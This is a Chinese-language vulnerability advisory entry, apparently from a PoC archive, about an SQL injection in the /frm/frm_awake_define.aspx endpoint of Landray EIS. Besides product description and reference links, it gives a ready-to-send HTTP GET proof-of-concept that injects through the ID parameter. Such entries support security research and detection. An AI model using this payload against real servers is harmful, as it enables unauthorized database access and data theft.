---
title: 蓝凌EIS /frm/frm_awake_define.aspx SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 蓝凌
product: 蓝凌EIS
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/mbYTn6kxAqYMA4k5BvgvQ-4gpyTYbEIRz1D-IYrTw33QV7PXV7uwgZ4PPx9bFQRIYK7phDD8jTAyLzO95dXdsY-Kur3wsFrzibYu1g
references:
- https://cn-sec.com/archives/2428707.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0rpt_listreport_definefield.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/landray-eis-fl_define_edit-sqli.html
- https://blog.csdn.net/qq_36618918/article/details/135485555
- https://xsx.tw/exploit/3430/
- https://www.cnblogs.com/0neOr2eR0/p/18723789
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0UniformEntry.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-19181).md
- https://cn-sec.com/archives/2544293.html
- https://blog.csdn.net/nnn2188185/article/details/136441056
---

# 蓝凌EIS /frm/frm_awake_define.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mbYTn6kxAqYMA4k5BvgvQ-4gpyTYbEIRz1D-IYrTw33QV7PXV7uwgZ4PPx9bFQRIYK7phDD8jTAyLzO95dXdsY-Kur3wsFrzibYu1g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌EIS
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

蓝凌EIS（Landray EIS）是深圳市蓝凌软件股份有限公司推出的一款企业级智慧协同平台，是大型企业数字化转型的首选平台。该产品采用多层架构设计，涵盖协同办公、流程管理、知识管理、财务管理等核心业务模块，支持多组织、多账簿的复杂业务场景，广泛应用于制造、能源、交通、金融等国民经济重点行业。蓝凌EIS /frm/frm_awake_define.aspx 接口存在SQL注入漏洞，攻击者可获取数据库敏感信息。

## PoC

```http
GET /frm/frm_awake_define.aspx?ID=1%20and%201=sys.fn_sqlvarbasetostr(HashBytes('MD5','2257'))--+ HTTP/1.1
```

独立文件：[`pocs/2026/2026_蓝凌eis-frm-frm-awake-define-aspx-sql-注入漏洞.http`](../../pocs/2026/2026_蓝凌eis-frm-frm-awake-define-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://cn-sec.com/archives/2428707.html
- https://github.com/adysec/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0rpt_listreport_definefield.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/landray-eis-fl_define_edit-sqli.html
- https://blog.csdn.net/qq_36618918/article/details/135485555
- https://xsx.tw/exploit/3430/
- https://www.cnblogs.com/0neOr2eR0/p/18723789
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEIS%E6%99%BA%E6%85%A7%E5%8D%8F%E5%90%8C%E5%B9%B3%E5%8F%B0UniformEntry.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E(XVE-2024-19181).md
- https://cn-sec.com/archives/2544293.html
- https://blog.csdn.net/nnn2188185/article/details/136441056
